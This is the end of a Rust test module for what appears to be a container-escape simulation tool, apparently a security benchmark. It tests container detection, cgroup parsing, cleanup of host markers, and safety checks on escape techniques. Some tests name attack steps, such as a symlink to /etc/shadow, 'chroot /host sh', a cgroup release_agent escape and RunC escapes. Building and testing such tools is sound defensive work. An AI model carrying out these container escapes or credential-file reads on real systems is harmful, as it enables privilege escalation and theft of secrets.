        assert!(!Command::new("ln").args(args).output().await.unwrap().status.success());
        fs::remove_dir(&taken).unwrap(); // (still empty)
        assert!(include_str!("container_escape.rs").contains("Command::new(\"ln\").args([\"-s\", \"-T\", target, link])"));
        assert_eq!(fs::read_dir(d.path()).unwrap().count(), 0);
        symlink("/", &link).unwrap(); // someone's own: left alone
        let finding = attempt_symlink("/etc/shadow", link.to_str().unwrap()).await;
        assert!(finding.contains("not run"), "{finding}");
        assert_eq!(fs::read_link(&link).unwrap(), Path::new("/"));
    }

    /// `chroot /host sh` ran /host/bin/sh as root, whoever /host belonged to.
    #[test]
    fn a_root_directory_another_user_can_change_is_never_run_from() {
        let d = tempfile::tempdir().unwrap();
        let root = d.path().join("host");
        fs::create_dir_all(root.join("usr/bin")).unwrap();
        for p in ["", "usr", "usr/bin"] {
            fs::set_permissions(root.join(p), fs::Permissions::from_mode(0o755)).unwrap();
        }
        symlink("usr/bin", root.join("bin")).unwrap();
        trusted_root(root.to_str().unwrap()).unwrap();
        fs::set_permissions(root.join("usr/bin"), fs::Permissions::from_mode(0o777)).unwrap();
        let e = trusted_root(root.to_str().unwrap()).unwrap_err();
        assert!(e.contains("usr/bin can be changed"), "{e}");
        fs::set_permissions(root.join("usr/bin"), fs::Permissions::from_mode(0o755)).unwrap();
        fs::set_permissions(&root, fs::Permissions::from_mode(0o1777)).unwrap();
        assert!(trusted_root(root.to_str().unwrap()).is_err());
    }

    /// A marker that could not be removed from the host was a debug line.
    #[tokio::test]
    async fn a_host_marker_left_behind_is_an_error() {
        let d = tempfile::tempdir().unwrap();
        let marker = d.path().join("signalbench_priv_escape_marker");
        let path = marker.to_str().unwrap();
        fs::write(&marker, b"x").unwrap();
        remove_host_marker("[t]", &["env"], path).await.unwrap();
        assert!(!marker.exists());
        // the way in is gone, but the file can be seen from here
        fs::write(&marker, b"x").unwrap();
        remove_host_marker("[t]", &["false"], path).await.unwrap();
        assert!(!marker.exists());
        let e = remove_host_marker("[t]", &["false"], path).await.unwrap_err();
        assert!(e.contains("not removed"), "{e}");
    }


    /// val110 PKC-15: cgroup v2 + private cgroupns containers read "0::/"
    /// in /proc/1/cgroup and were taken for hosts.
    #[test]
    fn cgroup_v2_containers_are_recognised() {
        assert_eq!(
            classify_container_signals(true, b"", Some("ext4"), "0::/", None).as_deref(),
            Some("podman")
        );
        assert_eq!(
            classify_container_signals(false, b"PATH=/bin\0container=lxc\0TERM=dumb\0", None, "0::/", None)
                .as_deref(),
            Some("lxc")
        );
        assert_eq!(
            classify_container_signals(false, b"", None, "0::/init.scope", Some("systemd-nspawn"))
                .as_deref(),
            Some("systemd-nspawn")
        );
        assert_eq!(
            classify_container_signals(false, b"", Some("overlay"), "0::/\n", None).as_deref(),
            Some("overlay-root")
        );
        // a systemd host: PID 1 in /init.scope, no markers -- even on an overlay root
        assert_eq!(
            classify_container_signals(false, b"HOME=/\0", Some("overlay"), "0::/init.scope", Some("none")),
            None
        );
        assert_eq!(
            classify_container_signals(false, b"", Some("ext4"), "0::/", None),
            None
        );
    }

    #[test]
    fn root_fstype_is_read_from_mountinfo() {
        let mi = "22 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw\n\
                  30 22 0:26 / /tmp rw shared:2 - tmpfs tmpfs rw\n";
        assert_eq!(root_fstype_from_mountinfo(mi).as_deref(), Some("ext4"));
        let mi = "300 280 0:50 / / rw,relatime - overlay overlay rw,lowerdir=/l\n";
        assert_eq!(root_fstype_from_mountinfo(mi).as_deref(), Some("overlay"));
    }

    /// val110 PKC-16: escape verdicts were given on bare hosts.
    #[test]
    fn host_verdicts_say_not_applicable() {
        let v = "cgroup release_agent escape potentially possible".to_string();
        assert_eq!(host_qualified_verdict(true, v.clone()), v);
        let h = host_qualified_verdict(false, v);
        assert!(h.starts_with("Host, not a container: escape verdict not applicable"), "{h}");
    }

    /// val110 PKC-08: the rdma v1 hierarchy outlived the run.
    #[test]
    fn proc_cgroups_hierarchy_is_parsed() {
        let c = "#subsys_name\thierarchy\tnum_cgroups\tenabled\n\
                 cpu\t0\t47\t1\nrdma\t1\t2\t1\nmisc\t0\t47\t1\n";
        assert_eq!(cgroup_v1_hierarchy(c, "rdma"), Some(1));
        assert_eq!(cgroup_v1_hierarchy(c, "cpu"), Some(0));
        assert_eq!(cgroup_v1_hierarchy(c, "memory"), None);
        assert_eq!(cgroup_v1_num_cgroups(c, "rdma"), Some(2));
        assert_eq!(cgroup_v1_num_cgroups(c, "cpu"), Some(47));
    }

    /// val110 PKC-14: on a host the RunC escapes said success while skipping.
    #[tokio::test]
    async fn runc_escapes_on_a_host_are_unavailable_not_executed() {
        if detect_container_environment_with_prefix("test").is_container {
            eprintln!("running inside a container: the host case cannot be tested here");
            return;
        }
        let config = TechniqueConfig::default();
        let techniques: Vec<Box<dyn AttackTechnique>> = vec![
            Box::new(RunCMaskedPathEscape {}),
            Box::new(RunCConsoleEscape {}),
            Box::new(RunCProcfsEscape {}),
        ];
        for t in techniques {
            let r = t.execute(&config, false).await.unwrap();
            assert_eq!(
                result_state(&r, false),
                State::Unavailable,
                "{}: {}",
                r.technique_id,
                r.message
            );
        }
    }

    /// v1.10 rc 2, F8 and TG-7: every mount of T1611.012 to .014 that a root
    /// run makes is in a namespace whose mounts the host does not see.
    #[test]
    fn mounts_are_made_in_a_private_namespace() {
        assert_eq!(OWN_MOUNTS, ["--mount", "--propagation", "private"]);
        let source = include_str!("container_escape.rs");
        let made = source.split("async fn mount_in_own_namespace").nth(1).unwrap();
        let made = made.split("\n}\n").next().unwrap();
        assert!(made.contains("Command::new(\"unshare\").args(OWN_MOUNTS).arg(\"mount\")"), "{made}");
    }

}
